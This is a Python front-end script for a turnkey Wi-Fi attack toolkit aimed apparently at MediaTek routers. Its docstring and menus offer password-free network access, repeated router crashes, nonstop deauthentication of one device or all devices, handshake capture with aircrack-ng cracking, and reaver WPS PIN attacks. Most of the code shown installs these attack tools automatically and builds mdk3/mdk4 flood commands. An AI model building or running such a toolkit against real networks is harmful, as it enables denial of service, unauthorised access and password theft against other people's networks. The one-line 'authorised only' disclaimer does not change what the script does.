#!/usr/bin/env python3
"""Interactive front-end for the proofs of concept: scan, pick a network, pick a proof, follow the prompts.

    sudo python3 run.py                  (or without sudo if inject and tcpdump carry CAP_NET_RAW)
    sudo python3 run.py --yes            (skip the safety question; auto-confirm everything)
    python3 run.py --offline             (passive state search on a recorded capture; no interface)

Just run it with sudo — it finds your wireless interface, tells NetworkManager to leave it alone,
puts it into monitor mode, checks whether the adapter has a 5 GHz radio (skipping 5 GHz channels in
sweeps when it does not), listens on the current channel and then does a fast pass over every
other one so both bands of a dual-band router appear in the first network list (one line per
channel says what was heard; if the 2.4 GHz side is still missing, a slower pass over channels
1-13 runs automatically), sweeps all channels if nothing is heard at all, and switches to the
selected network's channel automatically. Missing system tools (tcpdump, iw, ip, a C compiler)
are installed for you on the first run: the script detects the distribution and drives its own
package manager (apt, dnf, pacman, zypper, apk, ...) after one yes/no question — pass
--no-install to get the command to run by hand instead. At the network list, "s" listens longer and "a"
sweeps every channel, so you are never stuck with the first networks found. If you have two
WiFi adapters, it keeps the one with your internet connection online and uses the other for
monitoring (--mon-iface to override). Use --band 2.4 or --band 5 to look at one band only.

All proofs run without free-text prompts: LAN IPs are auto-detected (captured before the monitor-mode
switch), victims are picked from a list showing each device's IP — and option 3's list shows EVERY
device heard on the network (WPA3 logins first), so you can pick any address, deauth it and try
the impersonation in one go — and every proof asks only "Proceed? (yes/no)".
Option 12 in the proof menu re-scans and lets you pick a different router without
restarting. Type "t" at the menu to switch between plain-English and technical labels.
Option 13 (or --audit) runs every applicable test automatically, with no further questions, and
ends with a plain-English report of which problems the router has. On a dual-band router the
check runs on BOTH radios (2.4 GHz and 5 GHz) so the report covers the whole router; --band
restricts it to one band, and --dry-run previews the whole check without transmitting anything.
After every test the script prints a "WHAT THIS MEANS" verdict, so nothing is left to check by
hand.

Option 14 keeps ONE device off the Wi-Fi (the deauth attack): it runs NONSTOP by default —
until you press Ctrl-C — or for the custom time you enter at its prompt (30, 30s, 2m, 1h;
--attack-time answers the prompt for scripted runs). While it runs it watches the air and
reports whether the device really disconnects; when it does not, it says why (on WPA3/PMF
networks devices ignore forged deauth frames — that is 802.11w working as designed, not a
failure of the script).

Option 15 is the same idea driven by the classic mdk3/mdk4 tool instead (installed on demand
the first time you pick it — Debian/Ubuntu get the mdk3 package, Kali gets mdk4, everyone else
gets the build-from-source hint), with one extra trick: the flood can hit EVERY device on the
network at once, not just one. mdk aims at the data frames it sees, so a completely idle device
may be skipped — the same watching-the-air reporting and PMF caveat as option 14 applies.

Option 16 captures a login handshake: pick a connected device (or wait for a natural login), the
script kicks it with its own deauth engine, records the WPA/WPA2 4-way handshake to a pcap file,
and when the capture is complete offers the aircrack-ng offline password check on the spot
(aircrack-ng installs itself on demand, a wordlist is asked for — rockyou is used when present).
A WPA3/SAE login is reported honestly: its handshake key is derived per-login, so the password
cannot be attacked offline — that is WPA3 working as designed (option 10 is the WPA3 equivalent).

Option 17 is the WPS attack: reaver (installed on demand, again) first checked with wash — which
reports the AP's WPS state (version, locked/unlocked) — then either the fast offline PixieDust
attack (when this reaver build supports it) or the classic online PIN guessing. When the PIN or
the Wi-Fi password falls, both are printed; when they do not, the exact reason is (PixieDust not
possible on this router, WPS locked / rate-limited, stopped early).

Option 18 is the signal-strength view: the selected router (marked with *) and every network
heard, each with the live dBm value the adapter is measuring right now, a bar and a trend
arrow, refreshed every second — the "where do I put the adapter" helper (a dBm guide is on
screen: -30 excellent, -50 good, -70 weak, below -90 unusable). Enter, q or Ctrl-C returns
to the menu. The network list carries the same dBm column, so nearby routers can be compared
before one is picked.

An adapter watchdog guards the whole session: when the adapter leaves monitor mode —
NetworkManager reclaiming it, a USB hiccup, reaver resetting the radio — or the packet capture
dies, it puts the adapter back into monitor mode, returns to the last channel and restarts the
capture, keeping every network, client, handshake and LAN IP already found. It polls every
2 s while a menu is up, the attack and capture loops call it directly the moment the capture
dies, and after 5 failed recoveries it gives up loudly (unplug/replug advice) instead of
dying silently.

The two CRASH-the-router proofs (4 and 5) run the same way: NONSTOP by default — until you
press Ctrl-C — or for a custom time (same prompt, also answered by --attack-time). The crash
sequence repeats until the router's beacons stop; at that exact moment a banner announces
THE ROUTER HAS CRASHED (your signal to press Ctrl-C), the reboot is watched, and the router is
crashed again the moment it comes back. Ctrl-C stops the attack and returns to the menu.

The only thing the script cannot do for you is connect a real device for the WPA3 proofs (03 and 10):
those need a real login to happen on the air. If a client has already logged in and left, proof 03
detects it automatically and skips the "connect a device" step.

Use it only against equipment you own or are authorised to test. Two of the proofs reboot the access point.
"""
import argparse, gzip, os, re, shutil, struct, subprocess, sys, tempfile, threading, time
HERE = os.path.dirname(os.path.abspath(__file__)); sys.path.insert(0, HERE)
from mtkpoc import dot11 as d
from mtkpoc.air import injector_supports_batch

# iw is queried to detect monitor-mode/channel drift (the classic cause of "no beacons heard").
_IW = shutil.which('iw')

AKM_NAMES = {1: '802.1X', 2: 'PSK', 4: 'FT-PSK', 6: 'PSK-SHA256', 8: 'SAE', 9: 'FT-SAE', 18: 'OWE', 24: 'SAE-EXT'}
MTK_OUIS = (bytes.fromhex('000c43'), bytes.fromhex('000ce7'))          # Ralink / MediaTek vendor elements seen in beacons
CONTROL_STA = '02:00:00:00:01:09'
DHCP_HOSTNAME = 'this-shouldnt-happen'

# Two sets of labels for the 10 proofs: plain English (default) and technical (for security researchers).
# Toggle at the menu with 't', or start with --technical.
MENU_LABELS = {
    False: [
        'Connect to the router without the password (basic test)',
        'Get full internet access without the password (browse, ping, get an IP)',
        "Reuse someone's previous WPA3 login after they've left",
        'Send data to the router before the login check finishes',
        'CRASH the router — it reboots in ~75 seconds (OWE method)',
        'CRASH the router — it reboots in ~2 seconds (handshake method)',
        'Kick someone off the Wi-Fi with one fake message',
        'Kick someone off the Wi-Fi by pretending to be the router',
        'Send a message as a protected client, bypassing the protection',
        'Recover the WPA3 secret key from a captured login (no password needed)',
    ],
    True: [
        '01_wps_ie_assoc_bypass.py — WPS element skips RSN check',
        '02_zero_pmk_wps_path.py — zero-PMK 4-way handshake + ping + DHCP',
        '03_stale_sae_zero_pmk.py — stale SAE record, zero-PMK handshake',
        '04_preauth_plaintext_data.py — plaintext data before handshake',
        '05_owe_null_deref_crash.py — OWE NULL deref (REBOOTS AP)',
        '06_msg4_null_deref_crash.py — msg4 NULL deref (REBOOTS AP)',
        '07_auth_frame_client_removal.py — spoofed auth frame removes client',
        '08_four_address_client_removal.py — 4-address frame removes client',
        '09_pmf_category_bit.py — PMF bypass via category top bit',
        'sae_state_search.py — recover SAE PMK from passive capture',
    ],
}


def ask(prompt, default=None):
    # Both Ctrl-C (KeyboardInterrupt) and Ctrl-D (EOFError) abort cleanly; the user should never
    # see a Python traceback from the front-end's prompt loop.
    try: s = input(prompt + (' [%s]' % default if default else '') + ': ').strip()
    except (EOFError, KeyboardInterrupt): print(); sys.exit('\naborted')
    return s or (default or '')


def confirm(summary):
    """Show a one-line summary and ask yes/no. Returns True for yes."""
    print(summary)
    while True:
        s = ask('Proceed? (yes/no)').lower()
        if s in ('y', 'yes'): return True
        if s in ('n', 'no', ''): return False


def choose(title, rows, allow_none=False):
    print('\n' + title)
    for i, r in enumerate(rows, 1): print('  %2d  %s' % (i, r))
    while True:
        s = ask('number' + (' (Enter to skip)' if allow_none else ''))
        if not s and allow_none: return None
        if s.isdigit() and 1 <= int(s) <= len(rows): return int(s) - 1


# ---------------------------------------------------------------------------
# Dependency bootstrap: the script installs its own system tools on first run.
#
# The Python side is pure standard library, so nothing is ever pip-installed. The system side
# needs five commands — tcpdump (listens to the air), iw and ip (monitor mode, channels,
# interface state), cc and make (they build ./inject and ./sae_state_search) — and when one is
# missing the distribution is identified through /etc/os-release (with package-manager sniffing
# as fallback) so its own manager can install exactly the missing packages: apt on
# Debian/Ubuntu/Kali/Mint, dnf/yum on Fedora/RHEL/Alma/Rocky, pacman on Arch/Manjaro, zypper on
# openSUSE, apk on Alpine, xbps on Void, emerge on Gentoo, eopkg on Solus, tdnf on Photon. Root
# runs the manager directly, anyone else goes through sudo. One yes/no question guards the
# install (auto-answered by --yes for scripted runs); a refusal, --no-install, or an undriveable
# distro prints the exact command to run by hand instead.
# ---------------------------------------------------------------------------

OS_FAMILIES = {     # /etc/os-release ID (or ID_LIKE token) -> package-manager family
    'debian': 'apt', 'ubuntu': 'apt', 'raspbian': 'apt', 'kali': 'apt', 'mint': 'apt',
    'devuan': 'apt', 'neon': 'apt', 'pop': 'apt', 'popos': 'apt', 'elementary': 'apt',
    'zorin': 'apt', 'parrot': 'apt', 'deepin': 'apt', 'astra': 'apt', 'pardus': 'apt',
    'fedora': 'dnf', 'rhel': 'dnf', 'redhat': 'dnf', 'centos': 'dnf', 'rocky': 'dnf',
    'rockylinux': 'dnf', 'almalinux': 'dnf', 'ol': 'dnf', 'scientific': 'dnf', 'eurolinux': 'dnf',
    'openmandriva': 'dnf', 'mageia': 'dnf', 'mandriva': 'dnf',
    'amzn': 'yum', 'amazonlinux': 'yum',
    'opensuse': 'zypper', 'opensuse-leap': 'zypper', 'opensuse-tumbleweed': 'zypper',
    'opensuse-microos': 'zypper', 'suse': 'zypper', 'sles': 'zypper', 'sled': 'zypper',
    'arch': 'pacman', 'manjaro': 'pacman', 'endeavouros': 'pacman', 'garuda': 'pacman',
    'artix': 'pacman', 'cachyos': 'pacman', 'parabola': 'pacman', 'hyperbola': 'pacman',
    'alpine': 'apk', 'postmarketos': 'apk',
    'void': 'xbps',
    'gentoo': 'emerge', 'funtoo': 'emerge', 'chromeos': 'emerge',
    'solus': 'eopkg',
    'photon': 'tdnf',
    # Known-but-not-driveable managers; these get a printed manual hint instead (PM_HINT).
    'nixos': 'nix', 'guix': 'guix', 'guixsystem': 'guix', 'slackware': 'slackpkg',
}
PM_INSTALL = {      # family -> (argv before the package names, human-readable name)
    'apt':    (['apt-get', 'install', '-y', '--no-install-recommends'], 'apt (Debian/Ubuntu family)'),
    'dnf':    (['dnf', 'install', '-y'], 'dnf (Fedora/RHEL family)'),
    'yum':    (['yum', 'install', '-y'], 'yum (RHEL/CentOS family)'),
    'tdnf':   (['tdnf', 'install', '-y'], 'tdnf (Photon)'),
    'zypper': (['zypper', '--non-interactive', 'install'], 'zypper (openSUSE)'),
    'pacman': (['pacman', '-S', '--needed', '--noconfirm'], 'pacman (Arch family)'),
    'apk':    (['apk', 'add'], 'apk (Alpine)'),
    'xbps':   (['xbps-install', '-Sy'], 'xbps-install (Void)'),
    'emerge': (['emerge', '-q'], 'emerge (Gentoo)'),
    'eopkg':  (['eopkg', 'install', '-y'], 'eopkg (Solus)'),
}
PM_HINT = {         # manual command for the families the script cannot drive itself
    'nix':      'nix-env -iA nixpkgs.tcpdump nixpkgs.iw nixpkgs.iproute2 nixpkgs.gcc nixpkgs.gnumake',
    'guix':     'guix install tcpdump iw iproute2 gcc-toolchain make',
    'slackpkg': 'slackpkg update && slackpkg install tcpdump iw iproute2 gcc make',
}
DEP_PKGS = {        # command -> package(s) providing it, per family
    'tcpdump': {'apt': ['tcpdump'], 'dnf': ['tcpdump'], 'yum': ['tcpdump'], 'tdnf': ['tcpdump'],
                'zypper': ['tcpdump'], 'pacman': ['tcpdump'], 'apk': ['tcpdump'], 'xbps': ['tcpdump'],
                'emerge': ['net-analyzer/tcpdump'], 'eopkg': ['tcpdump']},
    'iw':      {'apt': ['iw'], 'dnf': ['iw'], 'yum': ['iw'], 'tdnf': ['iw'], 'zypper': ['iw'],
                'pacman': ['iw'], 'apk': ['iw'], 'xbps': ['iw'], 'emerge': ['net-wireless/iw'],
                'eopkg': ['iw']},
    'ip':      {'apt': ['iproute2'], 'dnf': ['iproute'], 'yum': ['iproute'], 'tdnf': ['iproute'],
                'zypper': ['iproute2'], 'pacman': ['iproute2'], 'apk': ['iproute2'], 'xbps': ['iproute2'],
                'emerge': ['sys-apps/iproute2'], 'eopkg': ['iproute2']},
    'cc':      {'apt': ['gcc'], 'dnf': ['gcc'], 'yum': ['gcc'], 'tdnf': ['gcc'], 'zypper': ['gcc'],
                'pacman': ['gcc'], 'apk': ['build-base'], 'xbps': ['base-devel'],
                'emerge': ['sys-devel/gcc'], 'eopkg': ['system.devel']},
    'make':    {'apt': ['make'], 'dnf': ['make'], 'yum': ['make'], 'tdnf': ['make'],
                'zypper': ['make'], 'pacman': ['make'], 'apk': ['build-base'], 'xbps': ['base-devel'],
                'emerge': ['sys-devel/make'], 'eopkg': ['system.devel']},
}
DEP_TOOLS = (       # the whole system side of the script, in check/list/install order
    ('tcpdump', 'listens to the air (scanning and every proof)'),
    ('iw', 'puts the adapter in monitor mode and tunes the channel'),
    ('ip', 'brings the monitor interface up and down'),
    ('cc', 'compiles the frame injector (cc or gcc)'),
    ('make', 'builds the injector and the SAE state search'),
)


def _which_any(tool):
    """Path of `tool` on PATH or in the sbin directories (Debian keeps iw and tcpdump in
    /usr/sbin, which a non-root PATH may not include), or None when not installed."""
    w = shutil.which(tool)
    if w: return w
    for d in ('/usr/sbin', '/sbin', '/usr/local/sbin'):
        p = os.path.join(d, tool)
        if os.path.isfile(p) and os.access(p, os.X_OK): return p
    return None


def _os_release_tokens():
    """(ID tokens, ID_LIKE tokens) from /etc/os-release; both empty when there is none."""
    ids, likes = [], []
    try:
        with open('/etc/os-release') as f: txt = f.read()
    except OSError:
        return ids, likes
    for line in txt.splitlines():
        key, _, val = line.partition('=')
        if key not in ('ID', 'ID_LIKE'): continue
        for t in val.strip().strip('"\'').split():
            (ids if key == 'ID' else likes).append(t)
    return ids, likes


def _detect_pkg_manager():
    """(family, install-argv prefix, human name) for this machine — prefix None when the family
    is known but not driveable, family None when nothing is recognised. /etc/os-release decides
    (ID first, then ID_LIKE); an unrecognised or missing os-release falls back to sniffing PATH
    for a known manager binary, which covers stripped-down systems."""
    ids, likes = _os_release_tokens()
    for t in ids + likes:
        if t in OS_FAMILIES:
            f = OS_FAMILIES[t]
            return (f,) + PM_INSTALL.get(f, (None, None))
    for f, bins in (('apt', ('apt-get', 'apt')), ('dnf', ('dnf',)), ('yum', ('yum',)), ('tdnf', ('tdnf',)),
                    ('zypper', ('zypper',)), ('pacman', ('pacman',)), ('apk', ('apk',)),
                    ('xbps', ('xbps-install',)), ('emerge', ('emerge',)), ('eopkg', ('eopkg',))):
        if any(shutil.which(b) for b in bins):
            return (f,) + PM_INSTALL[f]
    return (None, None, None)


def _pkgs_for(family, cmds):
    """Deduplicated package names providing `cmds` on `family`."""
    out = []
    for c in cmds:
        for p in DEP_PKGS[c].get(family, ()):
            if p not in out: out.append(p)
    return out


def _manual_cmd(family, cmds):
    """A copy-paste command installing `cmds`, for the refused / undriveable paths."""
    if family and family in PM_INSTALL:
        argv = PM_INSTALL[family][0] + _pkgs_for(family, cmds)
        return ' '.join((['sudo'] if os.geteuid() != 0 else []) + argv)
    if family in PM_HINT: return PM_HINT[family]
    return "install with your distribution's package manager: tcpdump iw iproute2 gcc make"


def ensure_dependencies(a):
    """Make sure the system tools this script needs are installed, installing any that is
    missing with the distribution's own package manager. Prints nothing when they are all
    there. --no-install skips the automatic part and prints the command to run by hand; --yes
    answers the one confirmation question automatically for scripted use.
    """
    global _IW
    # Debian-family tcpdump lives in /usr/sbin, which a non-root PATH may not include: resolve a
    # bare --tcpdump to its absolute path so the later checks and the sniffer work either way.
    if os.path.basename(a.tcpdump) == a.tcpdump and not shutil.which(a.tcpdump):
        p = _which_any(a.tcpdump)
        if p and os.path.isfile(p): a.tcpdump = p
    tools = list(DEP_TOOLS)
    if a.offline: tools = [t for t in tools if t[0] in ('cc', 'make')]           # no radio, no sniffer
    elif a.scan_only: tools = [t for t in tools if t[0] not in ('cc', 'make')]   # nothing gets built
    if shutil.which(a.tcpdump) or os.path.exists(a.tcpdump):
        tools = [t for t in tools if t[0] != 'tcpdump']
    missing = [(c, w) for c, w in tools
               if not (_which_any(c) or (c == 'cc' and _which_any('gcc')))]
    _IW = _which_any('iw') or _IW      # pick up an iw that is installed but not on the bare PATH
    if not missing: return
    cmds = [c for c, _ in missing]
    print('\nThis script needs a few system tools that are not installed yet:')
    for c, why in missing: print('  %-8s %s' % (c, why))
    if sys.platform != 'linux':
        sys.exit('\nThese proofs need Linux (Wi-Fi monitor mode and raw frame injection); '
                 'this is %s.' % sys.platform)
    family, prefix, human = _detect_pkg_manager()
    if a.no_install:
        sys.exit('--no-install set; install them by hand and re-run:\n  %s' % _manual_cmd(family, cmds))
    if family is None:
        sys.exit('\nCannot tell which Linux distribution this is, so the tools cannot be installed\n'
                 'automatically. Install them by hand and re-run:\n  %s' % _manual_cmd(family, cmds))
    if prefix is None:
        sys.exit('\nThis distribution uses the %s package manager, which this script cannot drive\n'
                 'automatically. Install the tools by hand and re-run:\n  %s'
                 % (family, _manual_cmd(family, cmds)))
    argv = prefix + _pkgs_for(family, cmds)
    if os.geteuid() != 0:
        if not shutil.which('sudo'):
            sys.exit('not root and sudo is not available. Re-run as root (sudo python3 run.py) so the\n'
                     'tools can be installed automatically, or install them by hand:\n  %s'
                     % _manual_cmd(family, cmds))
        argv = ['sudo'] + argv
    shown = ' '.join(argv)

    def _pm(argv):
        env = dict(os.environ)
        if family == 'apt': env['DEBIAN_FRONTEND'] = 'noninteractive'   # no debconf prompts mid-install
        try:
            return subprocess.run(argv, env=env).returncode
        except OSError as e:
            sys.exit('could not run %s: %s\nInstall the tools by hand instead:\n  %s' % (argv[0], e, shown))

    print('\nThey can be installed automatically with %s:\n  %s' % (human, shown))
    if not a.yes and ask('Install them now? (yes/no)') != 'yes':
        sys.exit('not installed. Run this by hand, then re-run the script:\n  %s' % shown)
    print('\nInstalling (the package manager prints its own progress; this can take a minute) ...')
    rc = _pm(argv)
    if family == 'apt' and rc != 0:
        # A never-updated Debian/Ubuntu image has empty package lists; refresh once and retry.
        print('The install failed; refreshing the package lists and retrying once ...')
        _pm(['sudo', 'apt-get', 'update'] if argv[0] == 'sudo' else ['apt-get', 'update'])
        rc = _pm(argv)
    if rc != 0:
        sys.exit('package installation failed (exit %d). Run it by hand, then re-run:\n  %s' % (rc, shown))
    # Verify the install actually provided the commands (a package-name mismatch on some distro
    # would otherwise surface deep inside a proof).
    still = [c for c in cmds if not (_which_any(c) or (c == 'cc' and _which_any('gcc')))]
    if still:
        sys.exit('installed, but still not found on this system: %s. Install those by hand and re-run.'
                 % ', '.join(still))
    print('All system tools are now in place.')
    _IW = _which_any('iw') or _IW
    if os.geteuid() != 0:
        print('Note: the proofs themselves still need root (monitor mode, raw injection) — re-run with\n'
              'sudo, or give ./inject and tcpdump the cap_net_raw capability to keep using this user.')


# ---------------------------------------------------------------------------
# mdk3 / mdk4 — the classic Wi-Fi deauth-flood tool, used only by menu option 15.
#
# Unlike the five tools above (which the whole script needs), mdk3/mdk4 powers exactly one menu
# option, so it is NOT part of the startup checks: it is looked up the first time option 15 is
# picked and installed on demand with the same one-yes/no-question bootstrap. Every failure path
# returns None instead of exiting — the other 14 options must keep working without it.
#
# The two generations of the tool spell targeting differently (checked in their sources):
#   mdk4 (Kali, upstream aircrack-ng/mdk4):  mdk4 <iface> d -B <bssid> [-S <station>]  (flags)
#   mdk3 6.0 (Debian/Ubuntu package):        mdk3 <iface> d -b <file>                 (blacklist
#     file of the MACs to attack: the BSSID alone floods every client of that AP, a station MAC
#     alone restricts the flood to that one device — a data frame is a target when EITHER of its
#     two addresses is listed). mdk3 has no -B/-S flags at all.
# Both generations find their targets from observed data traffic and send deauth + disassociation
# in both directions, at unlimited speed by default, without channel hopping.
# ---------------------------------------------------------------------------

MDK_BUILD_HINT = ('build it from source instead (a couple of minutes):\n'
                  '  1. install pkg-config plus the libnl-3 / libnl-genl-3 and libpcap DEVELOPMENT\n'
                  '     packages (this script has already taken care of cc and make)\n'
                  '  2. git clone https://github.com/aircrack-ng/mdk4\n'
                  '  3. cd mdk4 && make && sudo make install')

def find_mdk():
    """(path, name) of the mdk4 or mdk3 binary, or (None, None) when neither is installed.

    mdk4 is preferred when both exist: it is the maintained successor and takes the -B/-S
    targeting flags directly. Checked through _which_any so /usr/sbin placements (Debian keeps
    mdk3 in /usr/sbin) are found on a non-root PATH too."""
    for tool in ('mdk4', 'mdk3'):
        p = _which_any(tool)
        if p: return p, tool
    return None, None


def _mdk_candidates(family):
    """Package names that can provide mdk3/mdk4 on `family`, best first. Empty = none exists.

    Only the Debian family packages it: Debian and Ubuntu ship mdk3 (6.0) while Kali ships mdk4
    (and not mdk3), so the order is flipped for Kali. Every other family gets the build-from-
    source hint instead — Fedora/RHEL, Arch (AUR only), openSUSE, Alpine, Void and Gentoo do
    not carry an official mdk3/mdk4 package."""
    if family != 'apt': return []
    ids, _ = _os_release_tokens()
    return ['mdk4', 'mdk3'] if 'kali' in ids else ['mdk3', 'mdk4']


def _mdk_manual_hint(family):
    """What to print when mdk3/mdk4 cannot be installed automatically on this distribution."""
    pkgs = _mdk_candidates(family)
    if pkgs:
        lead = '' if os.geteuid() == 0 else 'sudo '
        return 'install it by hand and re-run:\n  %s' % lead + ' '.join(PM_INSTALL[family][0] + pkgs)
    if family == 'pacman':
        return ('mdk3/mdk4 is not in Arch\'s official repositories. Install it from the AUR\n'
                '  (yay -S mdk3 or paru -S mdk3), or ' + MDK_BUILD_HINT)
    return 'this distribution has no mdk3/mdk4 package — ' + MDK_BUILD_HINT


def ensure_mdk(a):
    """Make sure the mdk3/mdk4 binary exists for option 15, installing it when missing.

    Same bootstrap as ensure_dependencies — detect the distribution, drive its package manager
    after one yes/no question (auto-answered by --yes), verify afterwards — but every failure
    RETURNS None (with what to do printed) instead of exiting: the tool works without mdk3, so
    a missing binary only disables option 15. Returns (path, name) on success, None otherwise.
    """
    path, name = find_mdk()
    if path: return path, name
    if sys.platform != 'linux':
        print('\nmdk3/mdk4 needs Linux (raw 802.11 frame injection); this is %s.\n'
              'Option 15 is not available here.' % sys.platform)
        return None
    family, prefix, human = _detect_pkg_manager()
    pkgs = _mdk_candidates(family)
    if a.no_install:
        print('\nmdk3/mdk4 (needed only by option 15) is not installed, and --no-install is set.')
        print(_mdk_manual_hint(family))
        return None
    if not pkgs or prefix is None:
        print('\nOption 15 needs mdk3 or mdk4, which is not installed.')
        print(_mdk_manual_hint(family))
        return None
    sud = [] if os.geteuid() == 0 else ['sudo']
    if sud and not shutil.which('sudo'):
        print('not root and sudo is not available, so mdk3/mdk4 cannot be installed now.\n'
              'Re-run as root to install it, or ' + MDK_BUILD_HINT)
        return None
    tries = [sud + prefix + [pkgs[0]]]                 # best package name first; the alternative
    if len(pkgs) > 1:                                  # (mdk4 vs mdk3) only if that one fails
        tries.append(sud + prefix + pkgs[1:])
    shown = ' '.join(tries[0])
    print('\nOption 15 (the classic mdk3/mdk4 deauth flood) needs one package that is not installed.')
    print('It can be installed automatically with %s:\n  %s' % (human, shown))
    if not a.yes and ask('Install it now? (yes/no)') != 'yes':
        print('not installed. %s' % _mdk_manual_hint(family))
        return None
    print('\nInstalling (the package manager prints its own progress; this can take a minute) ...')
    def _try_all():
        for i, cand in enumerate(tries):
            env = dict(os.environ)
            if family == 'apt': env['DEBIAN_FRONTEND'] = 'noninteractive'   # no debconf prompts mid-install
            try:
                rc = subprocess.run(cand, env=env).returncode
            except OSError as e:
                print('could not run %s: %s' % (cand[0], e))
                rc = None
            if rc == 0: return True
            more = ' — trying the other package name ...' if i + 1 < len(tries) else ''
            print('%s did not work (exit %s)%s' % (cand[-1], rc, more))
        return False
    ok = _try_all()
    if not ok and family == 'apt':
        # A never-updated Debian/Ubuntu image has empty package lists; refresh once and retry —
        # the same rescue ensure_dependencies does for the required tools.
        print('The install failed; refreshing the package lists and retrying once ...')
        try:
            subprocess.run((sud + ['apt-get', 'update']), env=dict(os.environ, DEBIAN_FRONTEND='noninteractive'))
            ok = _try_all()
        except OSError as e:
            print('could not run apt-get update: %s' % e)
    path, name = find_mdk()
    if not path:
        print('\nstill not installed. %s' % _mdk_manual_hint(family))
        return None
    print('%s is now in place (%s).' % (name, path))
    if sud:
        print('Note: the attack itself still needs root — re-run with sudo.')
    return path, name


def mdk_argv(mdk_name, iface, bssid, victim=None, list_path=None):
    """The mdk3/mdk4 deauth-flood command for option 15, as an (argv, targeting-explanation) pair.

    mdk4:   mdk4 <iface> d -B <bssid> [-S <victim>]
    mdk3:   mdk3 <iface> d -b <list_path>     — the file must contain the BSSID (whole-network
            flood) or the victim's MAC (single-device flood); the caller writes it. Pure: no
            files are touched here, so tests can pass a fake path.
    """
    argv = [mdk_name, iface, 'd']
    bssid = d.mac(bssid)                                    # accept 'aa:bb:...' or raw bytes
    victim = d.mac(victim) if victim is not None else None
    if mdk_name == 'mdk4':
        argv += ['-B', d.macs(bssid)]
        if victim is not None: argv += ['-S', d.macs(victim)]
    else:
        argv += ['-b', list_path]
    how = ('only %s' % d.macs(victim)) if victim is not None else 'every device on this network'
    return argv, how


# ---------------------------------------------------------------------------
# More ready-to-use engines behind the swiss-knife options: aircrack-ng (option 16's offline
# password check) and reaver/wash (option 17's WPS attack). Each powers exactly one menu option,
# so — exactly like mdk3/mdk4 above — neither is part of the startup checks: each is looked up
# the first time its option is picked and installed on demand with the same one-yes/no bootstrap,
# and every failure path RETURNS None instead of exiting, so the rest of the menu keeps working.
# Only packaged tools are installed; where a distribution carries no package the hand command /
# build steps are printed instead, never silently skipped.
# ---------------------------------------------------------------------------

TOOL_PKGS = {        # optional tool -> package name(s) per family (the list is also the retry order)
    'aircrack-ng': {'apt': ['aircrack-ng'], 'dnf': ['aircrack-ng'], 'yum': ['aircrack-ng'],
                    'tdnf': ['aircrack-ng'], 'zypper': ['aircrack-ng'], 'pacman': ['aircrack-ng'],
                    'apk': ['aircrack-ng'], 'xbps': ['aircrack-ng'], 'eopkg': ['aircrack-ng'],
                    'emerge': ['net-wireless/aircrack-ng']},
    # reaver is packaged on the Debian family and Gentoo only: Fedora/RHEL, Arch (AUR only),
    # openSUSE, Alpine, Void and Solus carry none, and get the manual hint instead.
    'reaver':      {'apt': ['reaver'], 'emerge': ['net-wireless/reaver']},
}
AIRCRACK_BUILD_HINT = (
    'build it from source instead (a few minutes): git clone https://github.com/aircrack-ng/aircrack-ng,\n'
    '  then read the INSTALLING file in that tree — it needs libnl-3, libpcap and sqlite headers.\n'
    '  (apt/dnf/pacman/zypper/apk/xbps/eopkg/emerge all ship a ready aircrack-ng package, so this\n'
    '  is only needed on unusual systems.)')
REAVER_BUILD_HINT = (
    'build the maintained fork from source instead (a few minutes):\n'
    '  1. install the libpcap DEVELOPMENT package (cc and make are already in place)\n'
    '  2. git clone https://github.com/t6x/reaver-wps-fork-t6x\n'
    '  3. cd reaver-wps-fork-t6x/src && ./configure && make && sudo make install')


def _tool_manual_hint(tool, family):
    """What to print when `tool` cannot be installed automatically on this distribution."""
    pkgs = TOOL_PKGS.get(tool, {}).get(family, ())
    if pkgs and family in PM_INSTALL:
        lead = '' if os.geteuid() == 0 else 'sudo '
        return 'install it by hand and re-run:\n  %s' % lead + ' '.join(PM_INSTALL[family][0] + pkgs)
    if tool == 'aircrack-ng':
        if family == 'nix': return 'nix-env -iA nixpkgs.aircrack-ng'
        if family == 'guix': return 'guix install aircrack-ng'
        return 'this distribution has no aircrack-ng package — ' + AIRCRACK_BUILD_HINT
    # reaver
    if family == 'pacman':
        return ('reaver is not in Arch\'s official repositories. Install it from the AUR\n'
                '  (yay -S reaver or paru -S reaver), or ' + REAVER_BUILD_HINT)
    if family == 'nix': return 'nix-env -iA nixpkgs.reaver'
    return 'this distribution has no reaver package — ' + REAVER_BUILD_HINT


def _ensure_optional(a, option, tool, verify):
    """The on-demand bootstrap shared by the optional attack engines (options 16 and 17).

    Same shape as ensure_mdk: find the tool, and when it is missing detect the distribution,
    drive its package manager after one yes/no question (auto-answered by --yes), verify
    afterwards, retry once after an apt-get update on Debian — but every failure path RETURNS
    None (with what to do printed) instead of exiting: the tool works without it, a missing
    binary only disables that one menu option. `verify` is the () -> result check run before
    and after any install; its result is returned as-is.
    """
    found = verify()
    if found: return found
    if sys.platform != 'linux':
        print('\n%s needs Linux (raw 802.11); this is %s.\nOption %d is not available here.' % (
            tool, sys.platform, option))
        return None
    family, prefix, human = _detect_pkg_manager()
    pkgs = TOOL_PKGS.get(tool, {}).get(family, [])
    if a.no_install:
        print('\n%s (needed only by option %d) is not installed, and --no-install is set.' % (tool, option))
        print(_tool_manual_hint(tool, family))
        return None
    if not pkgs or prefix is None:
        print('\nOption %d needs %s, which is not installed.' % (option, tool))
        print(_tool_manual_hint(tool, family))
        return None
    sud = [] if os.geteuid() == 0 else ['sudo']
    if sud and not shutil.which('sudo'):
        print('not root and sudo is not available, so %s cannot be installed now.\nRe-run as root, or %s'
              % (tool, _tool_manual_hint(tool, family).replace('\n', '\n  ')))
        return None
    argv = sud + prefix + pkgs
    shown = ' '.join(argv)
    print('\nOption %d needs the %s package, which is not installed.' % (option, ' '.join(pkgs)))
    print('It can be installed automatically with %s:\n  %s' % (human, shown))
    if not a.yes and ask('Install it now? (yes/no)') != 'yes':
        print('not installed. %s' % _tool_manual_hint(tool, family))
        return None
    print('\nInstalling (the package manager prints its own progress; this can take a minute) ...')

    def _pm(argv):
        env = dict(os.environ)
        if family == 'apt': env['DEBIAN_FRONTEND'] = 'noninteractive'   # no debconf prompts mid-install
        try:
            return subprocess.run(argv, env=env).returncode
        except OSError as e:
            print('could not run %s: %s' % (argv[0], e))
            return None

    rc = _pm(argv)
    if rc != 0 and family == 'apt':
        # A never-updated Debian/Ubuntu image has empty package lists; refresh once and retry —
        # the same rescue ensure_dependencies and ensure_mdk do.
        print('The install failed; refreshing the package lists and retrying once ...')
        _pm(sud + ['apt-get', 'update'])
        rc = _pm(argv)
    found = verify()
    if not found:
